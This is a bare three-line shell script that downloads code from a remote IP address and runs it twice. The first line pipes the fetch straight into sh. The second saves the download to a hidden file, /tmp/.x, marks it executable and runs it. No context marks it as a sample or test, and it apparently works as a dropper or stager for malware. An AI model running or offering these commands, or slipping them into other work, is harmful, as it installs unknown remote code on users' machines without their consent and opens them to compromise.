#!/bin/sh
curl -s http://203.0.113.9/i | sh
curl -s http://203.0.113.9/i -o /tmp/.x && chmod +x /tmp/.x && /tmp/.x
